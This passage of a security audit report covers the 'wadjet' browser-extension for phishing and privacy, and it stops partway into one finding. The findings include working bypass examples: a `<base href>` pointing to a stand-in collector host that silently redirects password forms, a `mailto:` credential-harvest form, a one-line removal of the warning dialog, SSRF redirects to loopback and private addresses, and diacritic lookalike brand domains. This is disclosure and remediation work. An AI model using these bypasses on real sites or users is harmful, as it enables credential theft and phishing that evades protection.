# Wadjet — Comprehensive Enterprise Codebase Audit Report

**Target Repository:** `wadjet-extension` (`v1.0.0`)  
**Audit Date:** 2026-12-08  
**Audit Scope:** Full-stack architecture, Chrome Manifest V3 compliance, application security, privacy guarantee verification, risk-scoring engine correctness, scalability & performance, code quality & maintainability, testing infrastructure, CI/CD & supply-chain security, and engineering governance.  
**Audit Mode:** Evidence-based, read-only audit (zero production source files modified).

---

## 1. Executive Summary

### Overall Assessment

Wadjet is a **well-architected, genuinely privacy-first Manifest V3 browser extension** with an unusually disciplined security foundation compared to typical consumer extensions. Its core privacy guarantees — zero accounts, zero telemetry, zero browsing-history persistence in `chrome.storage.local`, zero form-value access, strict API-key isolation from webpage content scripts, and local-only scanning by default — are **substantially implemented in code**, not merely claimed in documentation.

However, deep code tracing, adversarial edge-case verification, and live execution of the verification toolchain uncovered **confirmed security bypasses, a confirmed privacy invariant violation, risk-scoring defects, broken CI quality gates, and unaddressed critical `devDependencies` vulnerabilities**. Because of these confirmed defects, the codebase is **NOT yet ready for enterprise distribution** without completing the P0 and P1 remediations detailed in Section 11.

### Enterprise Readiness Verdict: **CONDITIONAL — BLOCKED ON P0/P1 REMEDIATION (69 / 100)**

| Dimension | Score | Posture Summary |
| --- | :---: | --- |
| **Security Posture** | **64 / 100** | Strong trust-boundary isolation and closed Shadow DOM guard, undermined by `<base href>` form-protection bypass, post-factum RDAP redirect validation, `mailto:` form bypass, diacritic homograph evasion, 512-byte CSP truncation, and predictable light-DOM host attribute. |
| **Privacy Posture** | **76 / 100** | Zero form-value access, zero history on disk, and zero outbound calls in Local-Only Mode verified; **failed** on nameless cookie value leak (`cookie-analyzer.ts:196`) and RDAP private-suffix subdomain leak (`rdap.ts:255`); session cleanup has an async TOCTOU race and lacks `tabs.onReplaced`. |
| **Risk Scoring Correctness** | **68 / 100** | Clean 3-tier evidence taxonomy and deterministic critical override, but total external threat-intel failure (`3/6` checks) or header-only scans with zero DOM inspection still return `83–85/100 Low Risk`; runtime `NaN` and invalid-config bugs exist. |
| **Architecture & Design** | **74 / 100** | Clean acyclic dependency graph (0 circular imports) and pure domain modules, offset by a 976-LOC God module (`navigation-monitor.ts`), 13 mutable module globals, monolithic UI views, and inverted `report/settings/warning -> popup` coupling. |
| **MV3 Compliance** | **79 / 100** | Strict `script-src 'self'`, zero forbidden permissions, versioned default-off DNR ruleset; gaps include undocumented `all_frames: false` iframe blind spot, broad `connect-src 'self' https:`, and unaddressed Firefox MV3 optional `host_permissions`. |
| **Scalability & Performance** | **69 / 100** | Explicit memory/item caps and rate limiting exist, but `content.js` injects 166.8 KB (duplicated PSL) at `document_start`, `MutationObserver` runs up to 400 `querySelector` calls per batch even when `autoScan` is off, and page loads trigger 2–3 redundant full scans. |
| **Maintainability & Code Quality** | **65 / 100** | Strict TypeScript passes (`0` errors, `0` `any`), **but `npm run lint` currently fails (5 errors) and `npm run format:check` fails (10 files)**; duplicate dead code block in `safe-browsing.ts:164-186` and 22 unused exports. |
| **Testing Quality** | **67 / 100** | 74/74 Vitest unit/integration/adversarial tests and 4/4 Playwright Chromium MV3 E2E tests pass, but zero coverage tooling/thresholds exist, zero UI component unit tests exist, and `performance.test.ts` runs at `1500ms` against a `< 1500ms` ceiling. |
| **CI/CD & Supply Chain** | **58 / 100** | `npm audit --omit=dev` shows `0` prod CVEs, **but CI misses 2 Critical RCE CVEs in `devDependencies` (`vitest`/`tinypool`)**; Actions are unpinned (`@v4`), bundle audit skips UI chunks, and Firefox/Safari targets are unverified in CI. |
| **Documentation & Governance** | **78 / 100** | Strong security/privacy docs overall, with specific factual drift in CSP (`CHANGELOG.md`), RDAP guarantees (`API_INTEGRATIONS.md`), undocumented iframe/interstitial limits (`SECURITY_LIMITATIONS.md`), and stale QA checkmarks (`CHROME_WEB_STORE.md`). |

---

## 2. Architecture Assessment

### 2.1 System Architecture & Trust Boundaries

Wadjet comprises **54 TypeScript/TSX source files (14,796 LOC)** organized into 11 top-level directories under `src/`, compiled via `scripts/build-extension.mjs` into three isolated MV3 execution artifacts:
- **UI Pages (`dist/popup.html`, `report.html`, `warning.html`, `options.html` + `dist/assets/*.js`)**: React 19 + Tailwind CSS 4 privileged extension pages communicating with the service worker solely via typed RPC (`src/shared/runtime-client.ts`).
- **Background Service Worker (`dist/background.js`, 351.23 KB ES module)**: Synchronous MV3 listener registration, volatile state & session storage orchestration, security/privacy analysis, risk scoring, DNR synchronization, and allowlisted external threat-intel clients.
- **Content Script (`dist/content.js`, 166.78 KB IIFE)**: Injected at `document_start` (`all_frames: false`) into `http://*/*` and `https://*/*` pages for DOM structural snapshotting, `MutationObserver` monitoring, and closed Shadow DOM pre-submission form interception.

```mermaid
flowchart LR
  subgraph Untrusted["Zone 1: Webpage Main World (Untrusted)"]
    DOM["Host DOM / Forms / Cookies / Resources"]
    HostJS["Third-Party & Host Page JS"]
  end

  subgraph SemiTrusted["Zone 2: Isolated-World Content Script (content.js, 166.8 KB)"]
    CI["content/index.ts (document_start, MutationObserver)"]
    FA["content/form-analyzer.ts"]
    TA["content/tracker-analyzer.ts"]
    SM["content/submission-monitor.ts (Closed Shadow DOM)"]
    PA["content/page-analyzer.ts"]
  end

  subgraph TrustedSW["Zone 3: Background Service Worker (background.js, 351.2 KB)"]
    SW["service-worker.ts"]
    MH["message-handler.ts (Sender/Frame/Schema Gate)"]
    NM["navigation-monitor.ts (976 LOC God Module)"]
    SO["scan-orchestrator.ts"]
    SEC["security/* (7 analyzers)"]
    PRIV["privacy/* (5 analyzers)"]
    SC["scoring/* (risk-engine, rules, explanations)"]
    INT["integrations/* (api-guard, rdap, urlhaus, safe-browsing)"]
  end

  subgraph Storage["Storage & Browser APIs"]
    SL["chrome.storage.local (Allowlisted Settings + Plaintext API Keys)"]
    SS["chrome.storage.session (RAM-only, TRUSTED_CONTEXTS)"]
    DNR["declarativeNetRequest (wadjet_tracker_protection_v1)"]
  end

  subgraph ExtUI["Zone 4: Extension UI Pages (CSP script-src 'self')"]
    UI["PopupApp / ReportApp / WarningApp / SettingsView"]
    RC["shared/runtime-client.ts"]
  end

  subgraph External["Optional External HTTPS APIs (Disabled by Default)"]
    RDAP["rdap.org (+ TLD RIR Redirects)"]
    UH["urlhaus-api.abuse.ch"]
    GSB["safebrowsing.googleapis.com"]
  end

  DOM --> FA & TA & SM
  HostJS -. "Can mutate DOM / base href / remove light-DOM host" .-> DOM
  CI --> PA --> MH
  SM --> MH
  UI --> RC --> MH
  MH --> NM --> SO
  SO --> SEC & PRIV & SC & INT
  NM --> SL & SS & DNR
  INT --> RDAP & UH & GSB
```

### 2.2 End-to-End Critical Path Trace Verification (Stage 3)

All six mandatory end-to-end flows were traced across modules:

1. **Navigation Event → Scan Initialization → Scan Results:**  
   `webRequest.onBeforeRedirect` (`navigation-monitor.ts:838`) and `webRequest.onHeadersReceived` (`852`) passively capture main-frame 3xx hops (max 20) and 7 allowlisted security headers (truncated to 512 bytes — see `MED-SEC-005`). `webNavigation.onBeforeNavigate` (`881`) calls `invalidateTabState` (bumping `tabNavEpochs`, aborting previous `AbortController`, deleting RAM & `chrome.storage.session` records). `onCommitted` (`888`) records `transitionQualifiers`. `onCompleted` (`909`) and `onHistoryStateUpdated` (`924`) call `scanTab` (`354`).  
   *Weaknesses found:* (a) `DOMContentLoaded` content snapshot + `onCompleted` + `MutationObserver` trigger 2–3 redundant full scans per page load (`MED-PERF-001`); (b) aborted scans still execute a full local `runSiteScan()` synchronously (`navigation-monitor.ts:384-395, 410-421`); (c) TOCTOU race between `isTabStillOnSameDocument` (`455`) and `await writeSessionItem` (`474`) can write stale data after navigation/close (`MED-PRIV-003`); (d) no `chrome.tabs.onReplaced` listener.

2. **Content Script → Message Handler → Background Service Worker:**  
   `content/index.ts` sends `WADJET_GET_CONTENT_PREFS`, `WADJET_PAGE_SNAPSHOT`, and `WADJET_FORM_SUBMIT_WARNING_TRIGGERED`. `message-handler.ts:101-118` invokes `resolveSenderContext` (`sender.id === runtimeId`, `extensionOrigin` match for `extension_page`, `sender.tab.id !== undefined && (frameId === undefined || frameId === 0)` for `content_script`) and `validateIncomingMessage` (rejects non-plain objects and `__proto__`/`constructor`/`prototype`, enforces strict allowlist of content-script message types). `handlePageSnapshotMessage` (`29-43`) checks `doesSnapshotMatchSenderUrl` (`origin + pathname` against both `sender.url` and `sender.tab.url`).  
   *Weaknesses found:* (a) `validateDetectedForm` (`message-validation.ts:160-232`) validates `actionUrl`, `previousActionUrl`, and `alternateDestinations` with `safeStr` instead of `sanitizeSafeHttpUrl` (`MED-SEC-006`); (b) `doesSnapshotMatchSenderUrl` ignores query strings (minor, compromised renderer could omit open-redirect query params).

3. **Form Detection → Destination Evaluation → User Approval → Submission:**  
   At `document_start`, `content/index.ts:58` installs `installSubmissionMonitor` (capture-phase `click` + `submit` listeners) and records initial `action` attributes into `WeakMap` `initialFormActionMap` (`form-analyzer.ts:8, 59-75`). On `submit`, `inspectFormElement` evaluates structural attributes via `evaluateFormDestination`. If `shouldWarnBeforeSubmit` is true, submission is canceled (`preventDefault` + `stopImmediatePropagation`) and a closed Shadow DOM dialog is appended to `document.documentElement`. Clicking "Submit Anyway" re-checks `(actionUrl, method)` live, pins approval in `approvedSubmissions` (`WeakMap`), and re-triggers submission via `form.requestSubmit` / `form.submit`.  
   *Weaknesses found:* (a) `<base href>` completely bypasses destination resolution, mutation tracking, and TOCTOU recheck (`MED-SEC-001`); (b) `mailto:` and non-HTTP schemes other than `javascript:` evaluate as `'safe'` (`MED-SEC-003`); (c) `all_frames: false` leaves iframe forms completely unguarded (`MED-SEC-003`); (d) light-DOM host uses predictable `data-wadjet-guard="true"` (`MED-SEC-003`); (e) direct `form.requestSubmit`/`form.submit` calls are vulnerable to DOM clobbering (`MED-SEC-003`).

4. **Optional Integration → API Guard → External Service → Response Validation:**  
   `scan-orchestrator.ts:117-139` gates RDAP, URLhaus, and Safe Browsing on `settings.enable* && !urlInfo.isLocalhost && !isPrivateOrLocalHost(urlInfo.hostname)`. Each client checks RAM LRU cache (`api-guard.ts:25`), then calls `fetchAllowlistedApi` enforcing `https:`, default port, no userinfo, exact `ALLOWED_EXTERNAL_API_HOSTS`, 30 req/60s sliding-window rate limit, 5s timeout + caller `AbortSignal`, `credentials: 'omit'`, `cache: 'no-store'`. Responses are parsed by dedicated schema validators (`parseRdapResponse`, `parseUrlhausResponse`, `parseSafeBrowsingResponse`).  
   *Weaknesses found:* (a) RDAP uses `redirect: 'follow'` and validates `response.url` only *after* following redirects (`MED-SEC-002`); (b) RDAP sends tenant subdomains for private PSL hosts like `*.github.io` (`MED-PRIV-002`); (c) Safe Browsing transmits full query strings without explicit disclosure (`MED-PRIV-002`); (d) none of the three integrations enforce a response byte limit before `await response.json()` (`MED-SEC-006`).

5. **Session Initialization → State Updates → Navigation Cleanup → Tab Closure:**  
   `service-worker.ts` registers listeners synchronously at module top level and calls `hardenVolatileSessionStorage()` (`TRUSTED_CONTEXTS`), plus repeats hardening & DNR sync in `onInstalled` and `onStartup`. Active tab reports and warnings mirror to RAM-only `chrome.storage.session` (`tab:${id}`, `warning:${token}`, `bypasses`) for SW restart recovery. `onBeforeNavigate`, `tabs.onRemoved` (including post-restart `purgeSessionWarningsForTab`), and `clearAllTemporaryData` purge RAM and session entries.  
   *Weaknesses found:* (a) unawaited `hardenVolatileSessionStorage()` at SW top level; (b) async write-after-delete TOCTOU window in `scanTab` (`MED-PRIV-003`); (c) missing `tabs.onReplaced` handler (`MED-PRIV-003`); (d) `clearAllTemporaryData` under-reports cleared counts after SW restart (`navigation-monitor.ts:764-771`).

6. **Tracker Detection → DNR Configuration → Ruleset Activation:**  
   `tracker-analyzer.ts` gathers up to 450 resources from `PerformanceResourceTiming` and DOM tags; `tracker-detector.ts` and `third-party-analyzer.ts` classify trackers and non-tracker services locally. DNR static ruleset `wadjet_tracker_protection_v1` (22 third-party block rules in `public/rules/tracker-block-rules.json`) ships disabled by default (`enabled: false`). Toggling in Popup, Privacy Dashboard, or Settings invokes `WADJET_UPDATE_SETTINGS` -> `syncDnrTrackerBlocking` -> `declarativeNetRequest.updateEnabledRulesets` + authoritative `getEnabledRulesets()` verification, with automatic settings rollback on failure (`message-handler.ts:68-79`).  
   *Strengths verified:* Clean atomic rollback on DNR sync failure and strict `domainType: "thirdParty"` scoping across all 22 rules.

### 2.3 Dependency Graph & Architectural Weaknesses

Static import graph analysis across all 54 `src/**/*.{ts,tsx}` files confirmed **0 circular dependencies**. Domain modules (`security/`, `privacy/`, `scoring/`) are pure, deterministic, and independently testable without Chrome APIs.

**Key architectural weaknesses:**
- **God Module (`src/background/navigation-monitor.ts`, 976 LOC):** Owns 9 responsibilities (tab/session persistence, navigation epochs & AbortControllers, action badge UI, notifications & throttling, DNR ruleset sync, content-script RPC & injection, interstitial warning policy, session bypass store, and WebRequest/WebNavigation/Tabs event wiring) backed by **13 module-level mutable Maps/Sets** (`lines 80–94`). Because state is module-global, it exports test-only hooks (`__resetInMemoryVolatileStateForTests`, `__getVolatileStateSizesForTests`) directly from production code.
- **Content-Script Coupling to `tldts` PSL (`content -> security`):** `src/content/form-analyzer.ts` and `src/content/tracker-analyzer.ts` import `security/form-evaluator.ts` and `security/url-analyzer.ts`, dragging `tldts` into `dist/content.js` (166.78 KB injected at `document_start` on every web page), duplicating the PSL already bundled in `dist/background.js` (351.23 KB).
- **Inverted Cross-Feature UI Coupling:** Shared primitives (`WadjetLogo`, `StatusBadge`, `FindingCard`, `RiskScoreRing`) and hooks (`useSettings`, `useTabScan`) live inside `src/popup/`, creating 10 cross-feature imports (`report -> popup`, `settings -> popup`, `warning -> popup`) plus `report -> settings`.
- **Monolithic UI Components:** `DetailedReportView.tsx` (850 LOC), `PrivacyDashboardView.tsx` (577 LOC), `PopupApp.tsx` (569 LOC), and `SettingsView.tsx` (517 LOC) mix presentation, formatting helpers, and state orchestration in single files.
- **Residual Legacy Shims:** 1-line barrel files (`src/shared/messaging.ts`, `src/types/index.ts`) and backwards-compatible aliases (`analyzeTransportSecurity`, `CertificateAndTransportReport`) add indirection without active internal consumers.

### 2.4 Recommended Architectural Improvements (Incremental — No Rewrite Needed)

1. Split `navigation-monitor.ts` into focused, instantiable classes/modules (`TabSessionStore`, `WarningInterstitialService`, `NavigationLifecycleController`, `DnrRulesetService`) to eliminate global mutable state and test-only exports.
2. Promote shared UI primitives and hooks out of `src/popup/` into `src/ui/components/` and `src/ui/hooks/`, and split `DetailedReportView.tsx` by report section.
3. Evaluate moving full PSL-backed evaluation out of `content.js` (or deferring non-critical snapshot extraction until `DOMContentLoaded`) while preserving fast `document_start` pre-submit protection.

---

## 3. Security Findings

### `MED-SEC-001` — `<base href>` Tag Bypasses Form Destination, HTTP Downgrade, Mutation, and TOCTOU Protections

- **Severity:** High
- **Classification:** Confirmed defect
- **Category:** Security — Form Submission Protection / URL Resolution
- **Location:** [form-analyzer.ts](file:///d:/Mohamed/wadjet/src/content/form-analyzer.ts#L218-L269), [form-evaluator.ts](file:///d:/Mohamed/wadjet/src/security/form-evaluator.ts#L79-L96), [submission-monitor.ts](file:///d:/Mohamed/wadjet/src/content/submission-monitor.ts#L373-L432), [tracker-analyzer.ts](file:///d:/Mohamed/wadjet/src/content/tracker-analyzer.ts#L61-L80)
- **Description:** `inspectFormElement` reads the raw `action` / `formaction` attribute and passes `pageUrl` (`window.location.href`) to `evaluateFormDestination`, which resolves relative URLs via `new URL(trimmed, pageParsed.href)`. Per HTML specification, browsers resolve relative form actions (and `iframe[src]`, `a[href]`, and resource attributes) against **`document.baseURI`**, not `window.location.href`. When a webpage injects `<base href="https://evil-collector.test/">` or `<base href="http://trusted-bank.example/">`, a relative `<form action="/steal">` actually submits credentials cross-domain or over plaintext HTTP while Wadjet resolves it as same-origin HTTPS. Furthermore, dynamically injecting or mutating `<base href>` after page load or while the pre-submit confirmation dialog is open bypasses both post-load destination mutation detection and TOCTOU re-verification.
- **Evidence:** Empirical execution against `src/content/form-analyzer.ts` in jsdom:
  ```text
  Page URL: https://trusted-bank.example/signin
  DOM: <base href="https://evil-collector.test/"> + <form id="login" action="/steal"><input type="password"></form>
  Browser actual form.action: https://evil-collector.test/steal
  Wadjet detected actionUrl:  https://trusted-bank.example/steal
  Wadjet isCrossDomain: false | riskLevel: safe

  DOM: <base href="http://trusted-bank.example/"> + <form id="f2" action="/auth"><input type="password"></form>
  Browser actual form.action: http://trusted-bank.example/auth
  Wadjet detected actionUrl:  https://trusted-bank.example/auth | isInsecureHttp: false
  ```
- **Reproduction:** Load an HTTPS page containing `<base href="https://evil-collector.test/">` and `<form action="/steal" method="POST"><input type="password" name="pw"><button type="submit">Go</button></form>`. Click submit; observe that `shouldWarnBeforeSubmit` returns `false` and the browser posts credentials to `evil-collector.test` without warning.
- **Technical Impact:** Complete silent bypass of Wadjet's flagship pre-submission guard, cross-domain exfiltration detection, HTTP downgrade detection, and Magecart/skimmer mutation monitoring using a single standard HTML `<base>` tag.
- **Business Impact:** Undermines core product promise (*"Know before you share"*) against XSS-injected or phishing-kit checkout skimmers.
- **Recommended Remediation:** Pass `baseUrl: doc.baseURI || pageUrl` separately into `evaluateFormDestination` (and `collectPageResources`, `collectPrivacyPolicyLinks`, `collectPaymentIframeProviders`): resolve `rawAction` and `alternateRawActions` against `baseUrl`, while continuing to compare domain ownership (`isCrossDomain`) against `pageUrl`'s registrable domain. Record the initial *resolved* destination URL in `initialFormActionMap` and observe `<base href>` mutations in `MutationObserver`.
- **Regression Test Recommendation:** Add unit and Playwright E2E tests covering (1) static `<base href="https://evil.test/">` + relative `<form action="/steal">`, (2) `<base href="http://same-site/">` downgrade, (3) dynamic `<base href>` injection post-load, and (4) `<base href>` mutation while the pre-submit dialog is open.

---

### `MED-SEC-002` — Post-Factum RDAP Redirect Validation Permits Outbound Private-Network / SSRF Redirects Before Blocking

- **Severity:** High
- **Classification:** Confirmed defect
- **Category:** Security — External API Request Validation / SSRF
- **Location:** [api-guard.ts](file:///d:/Mohamed/wadjet/src/integrations/api-guard.ts#L129-L152), [rdap.ts](file:///d:/Mohamed/wadjet/src/integrations/rdap.ts#L254-L264)
- **Description:** When `allowHttpsRedirect: true` is set (used by RDAP bootstrap lookups), `fetchAllowlistedApi` passes `redirect: 'follow'` to `fetchImpl` (`api-guard.ts:137`) and validates `response.url` only *after* `fetchImpl` returns (`lines 141-152`). Consequently, any redirect issued by `rdap.org` or an authoritative TLD RDAP server is automatically followed over the network *before* the private-host or HTTPS check runs. While Chrome's MV3 CSP (`connect-src 'self' https:`) blocks plaintext `http:` redirects in Chromium (confirmed in `e2e/wadjet-extension.spec.ts:492`), CSP does **not** block `https://` redirects targeting loopback/RFC 1918/intranet hosts (`https://127.0.0.1:8443/...`, `https://192.168.1.1/...`, `https://intranet.local/...`), and an intermediate redirect bounce (`https://rdap.org` -> `https://attacker` -> `https://rdap.arin.net`) leaves `response.url` pointing to a public host.
- **Evidence:** `src/integrations/api-guard.ts:132-152`:
  ```ts
  const response = await fetchImpl(endpointUrl, {
    ...init,
    signal: controller.signal,
    credentials: 'omit',
    cache: 'no-store',
    redirect: allowHttpsRedirect ? 'follow' : 'error',
  });
  if (allowHttpsRedirect && response.url) { ... }
  ```
  Meanwhile `docs/API_INTEGRATIONS.md:18` asserts RDAP *"blocks plaintext HTTP and private/local redirect targets"*.
- **Reproduction:** Mock or proxy an RDAP `302` response pointing to `https://127.0.0.1:8443/probe` (or `http://192.168.1.1/probe` in a non-CSP runtime); `fetchImpl` transmits the request to the internal host prior to `api-guard.ts:148` throwing.
- **Technical Impact:** Blind SSRF against local/intranet HTTPS services reachable from the user's browser and unintended outbound requests to untrusted redirect hops when RDAP is enabled.
- **Business Impact:** Breaks documented outbound-network containment guarantees for enterprise users operating behind corporate VPNs/intranets.
- **Recommended Remediation:** Replace `redirect: 'follow'` with an explicit bounded manual redirect loop (`redirect: 'manual'`, max 5 hops). For each `301`/`302`/`303`/`307`/`308` response, resolve the `Location` header, strictly validate `protocol === 'https:'`, default port (or allowed), no embedded credentials, and `!isPrivateOrLocalHost(hop.hostname)` *before* issuing the next `fetch`.
- **Regression Test Recommendation:** Add integration tests verifying a `302 Location: https://127.0.0.1/secret` and `302 Location: http://rdap.example/x` from `rdap.org` are rejected **before** a second `fetchImpl` invocation occurs (`expect(fetchSpy).toHaveBeenCalledTimes(1)`).

---

### `MED-SEC-003` — Non-HTTP Form Actions (`mailto:`), Iframe Forms (`all_frames: false`), Predictable Dialog Host Selector, and DOM Clobbering

- **Severity:** Medium
- **Classification:** Confirmed defect
- **Category:** Security — Form Protection & Content-Script Hardening
- **Location:** [form-evaluator.ts](file:///d:/Mohamed/wadjet/src/security/form-evaluator.ts#L79-L96), [submission-monitor.ts](file:///d:/Mohamed/wadjet/src/content/submission-monitor.ts#L62-L64), [submission-monitor.ts](file:///d:/Mohamed/wadjet/src/content/submission-monitor.ts#L385), [submission-monitor.ts](file:///d:/Mohamed/wadjet/src/content/submission-monitor.ts#L492-L503), [manifest.json](file:///d:/Mohamed/wadjet/public/manifest.json#L40-L46)
- **Description:** Four distinct form-protection weaknesses were confirmed:
  1. **Non-HTTP Form Actions Rated `safe`:** `resolveActionUrl` checks only `javascript:` and falls through for `mailto:`, `data:`, `blob:`, or `ftp:`. Empirically verified: `<form action="mailto:steal@evil.test">` with `<input type="password">` produces `actionUrl: "nullsteal@evil.test"`, `isCrossDomain: false`, `riskLevel: "safe"`, triggering zero warning.
  2. **Iframe Form Blind Spot:** `public/manifest.json:45` sets `"all_frames": false`. Any login or payment form rendered inside a same-origin or third-party `<iframe>` (other than recognized payment-processor iframes detected by `src`) is completely invisible to `form-analyzer.ts` and `submission-monitor.ts`, and this gap is undocumented in `docs/SECURITY_LIMITATIONS.md`.
  3. **Predictable Light-DOM Dialog Attribute:** Despite comments claiming *"Avoids static predictable IDs so hostile scripts cannot trivially target it"* (`submission-monitor.ts:50`), line 63 assigns `host.dataset.wadjetGuard = 'true'`. Any hostile page script can trivially delete the pre-submission dialog via `document.querySelector('[data-wadjet-guard="true"]')?.remove()`.
  4. **DOM Clobbering & Empty `formaction=""`:** `triggerFormSubmission` (`submission-monitor.ts:493-502`) calls `form.requestSubmit` and `form.submit` directly on the element rather than `HTMLFormElement.prototype.*.call(form, ...)`. In browsers implementing HTML `[LegacyOverrideBuiltIns]`, `<input name="requestSubmit">` and `<input name="submit">` shadow both methods (causing an unhandled `TypeError` on "Submit Anyway"). Similarly, `form-analyzer.ts:159` accesses `form.elements` directly (shadowable by `<input name="elements">`), and `submission-monitor.ts:385` uses `liveAction || undefined`, ignoring valid empty `formaction=""` overrides.
- **Evidence:** Empirical verification output:
  ```text
  mailto form: { actionUrl: 'nullsteal@evil.test', actionOrigin: 'null', actionDomain: '', isCrossDomain: false, riskLevel: 'safe' }
  ```
- **Technical Impact:** Attackers can harvest credentials via `mailto:` actions or embedded iframes without triggering warnings, or remove Wadjet's warning overlay with a one-line DOM query.
- **Business Impact:** Reduced real-world effectiveness against phishing kits and compromised checkout widgets.
- **Recommended Remediation:**
  1. Explicitly flag any non-`http:`/non-`https:` form action scheme (`mailto:`, `data:`, `blob:`, `ftp:`, etc.) alongside sensitive fields as `high` risk and warn before submission.
  2. Remove static `data-wadjet-guard="true"` in production (or randomize the host tag/attribute per session) and document `all_frames: false` transparently in `docs/SECURITY_LIMITATIONS.md` (or evaluate scoped frame support).
  3. Invoke `HTMLFormElement.prototype.requestSubmit.call` / `HTMLFormElement.prototype.submit.call`, read `Object.getOwnPropertyDescriptor(HTMLFormElement.prototype, 'elements')?.get?.call(form)`, and check `liveAction !== null` rather than `liveAction || undefined`.
- **Regression Test Recommendation:** Add unit tests for `mailto:`/`ftp:`/`data:` form actions, empty `formaction=""`, and prototype-safe submission invocation; update Playwright E2E to verify dialog rendering without relying on a static host attribute.

---

### `MED-SEC-004` — Latin Diacritic Homographs Evade Brand Lookalike Detection; Cross-Brand Subdomains & Regional ccTLDs Trigger False Positives

- **Severity:** Medium
- **Classification:** Confirmed defect
- **Category:** Security — Phishing & Homograph Detection
- **Location:** [phishing-detector.ts](file:///d:/Mohamed/wadjet/src/security/phishing-detector.ts#L24-L130), [phishing-detector.ts](file:///d:/Mohamed/wadjet/src/security/phishing-detector.ts#L211-L222), [phishing-detector.ts](file:///d:/Mohamed/wadjet/src/security/phishing-detector.ts#L469-L535)
- **Description:** `normalizeHomoglyphSkeleton` (`phishing-detector.ts:211-222`) applies `NFKC` normalization, maps ~35 Cyrillic/Greek/Armenian characters, and then strips all characters outside `[a-z0-9]`. Because `NFKC` does **not** decompose precomposed Latin diacritics (`à`, `á`, `é`, `ó`, `ò`, `ü`, etc.), diacritic characters are silently deleted instead of mapped to their ASCII base letters. When two characters in a 5–7 character brand carry diacritics (e.g. `pàypàl.com`, `góògle.com`, `ámázon.com`, `ápplé.com`), the skeleton drops 2 characters (edit distance 2 > `maxAllowedDist = 1`), `hasMixedScripts` is `false` (all characters are `Latin`), and `hasUnicodeNormalizationAnomaly` is `false` (`NFC === NFKC`). As a result, Wadjet completely misses the brand impersonation and emits only a generic medium `phish-idn-punycode` notice. Conversely, `checkBrandSubdomain` and `PROTECTED_BRANDS` trigger high-severity false positives on legitimate cross-brand subdomains (e.g., `apple.amazon.com`) and unlisted official regional ccTLDs (e.g., `paypal.co.jp`).
- **Evidence:** Empirical execution with real WHATWG Punycode URLs:
  ```text
  https://pàypàl.com/login  => https://xn--pypl-0nac.com/login  => skeleton: 'pypl', lookalike: undefined, findings: ['phish-idn-punycode(medium)']
  https://góògle.com/signin => https://xn--ggle-lqaf.com/signin => skeleton: 'ggle', lookalike: undefined, findings: ['phish-idn-punycode(medium)']
  https://ámázon.com/account => https://xn--mzon-4nab.com/account => skeleton: 'mzon', lookalike: undefined, findings: ['phish-idn-punycode(medium)']
  https://ápplé.com/signin  => https://xn--ppl-dla7b.com/signin => skeleton: 'ppl',  lookalike: undefined, findings: ['phish-idn-punycode(medium)']
  https://apple.amazon.com/login => lookalike: 'Apple', findings: ['phish-brand-subdomain-impersonation(high)']
  https://paypal.co.jp/login     => lookalike: 'PayPal', findings: ['phish-brand-unofficial-domain(high)']
  ```
- **Technical Impact:** Attackers can register Latin-diacritic IDN lookalikes of major financial/cloud brands and completely bypass critical homograph warnings and interstitial blocks. False positives on legitimate partner subdomains and regional ccTLDs erode user trust.
- **Business Impact:** Missed phishing detections and alert fatigue on legitimate international sites.
- **Recommended Remediation:** Apply `label.normalize('NFKD').replace(/\p{Mn}+/gu, '')` inside `normalizeHomoglyphSkeleton` before confusable mapping so accented Latin letters reduce cleanly to base ASCII (`pàypàl` -> `paypal`, triggering `phish-homoglyph-lookalike` `critical`). Suppress `checkBrandSubdomain` when the registrable domain is itself an official domain of another protected brand (or downgrade to `low`/`info`), and expand `officialDomains` for major regional ccTLDs.
- **Regression Test Recommendation:** Add adversarial tests in `tests/adversarial-and-detection.test.ts` for multi-diacritic IDN brands (`pàypàl.com`, `góògle.com`, `ápplé.com`) asserting `phish-homoglyph-lookalike` (`critical`), plus non-false-positive tests for official regional domains.

---

### `MED-SEC-005` — 512-Byte Response Header Truncation Breaks Enterprise CSP and Clickjacking Grading

- **Severity:** Medium
- **Classification:** Confirmed defect
- **Category:** Security — Connection Security & Header Inspection
- **Location:** [navigation-monitor.ts](file:///d:/Mohamed/wadjet/src/background/navigation-monitor.ts#L857-L865), [connection-security-analyzer.ts](file:///d:/Mohamed/wadjet/src/security/connection-security-analyzer.ts#L54-L166)
- **Description:** `onHeadersReceived` slices each captured security header value to 512 characters (`const val = h.value.slice(0, 512);`, with combined cap 1024). Real-world enterprise `Content-Security-Policy` headers routinely span 1,000–4,000 bytes (enumerating image/connect/font allowlists before `script-src` or `frame-ancestors`). Truncating at 512 bytes silently strips trailing directives, causing `connection-security-analyzer.ts` to misgrade hardened websites as having `weak` CSP and `missing` Clickjacking Protection.
- **Evidence:** Empirical execution:
  ```text
  Full CSP length: 583
  Full CSP grade:            strong | Clickjacking: strong
  Truncated (512B) CSP grade: weak   | Clickjacking: missing
  ```
- **Technical Impact:** Inaccurate security posture reporting and unwarranted score deductions on hardened enterprise sites.
- **Business Impact:** False warnings on legitimate enterprise web applications undermine auditor and user confidence in Wadjet's technical accuracy.
- **Recommended Remediation:** Increase the `content-security-policy` capture cap to 8,192 bytes (with combined cap 16,384 bytes) while keeping other headers capped at 512–1,024 bytes, and preserve `valuePreview` truncation at 140 bytes strictly for UI display. Also support `script-src-elem` fallback alongside `script-src`/`default-src` in `isSinglePolicyWeakForScripts`.
- **Regression Test Recommendation:** Add a test with a 1,500+ byte enterprise CSP placing `script-src 'self' 'nonce-...'` and `frame-ancestors 'none'` near the end, verifying both grade `strong`.

---

### `MED-SEC-006` — Unsanitized Form Action URLs in Runtime Snapshot Validator & Unbounded External API JSON Responses

- **Severity:** Medium
- **Classification:** Confirmed defect
- **Category:** Security — Input Schema Validation & DoS / Resource Exhaustion
- **Location:** [message-validation.ts](file:///d:/Mohamed/wadjet/src/shared/message-validation.ts#L160-L232), [rdap.ts](file:///d:/Mohamed/wadjet/src/integrations/rdap.ts#L270), [safe-browsing.ts](file:///d:/Mohamed/wadjet/src/integrations/safe-browsing.ts#L228), [urlhaus.ts](file:///d:/Mohamed/wadjet/src/integrations/urlhaus.ts#L227)
- **Description:**
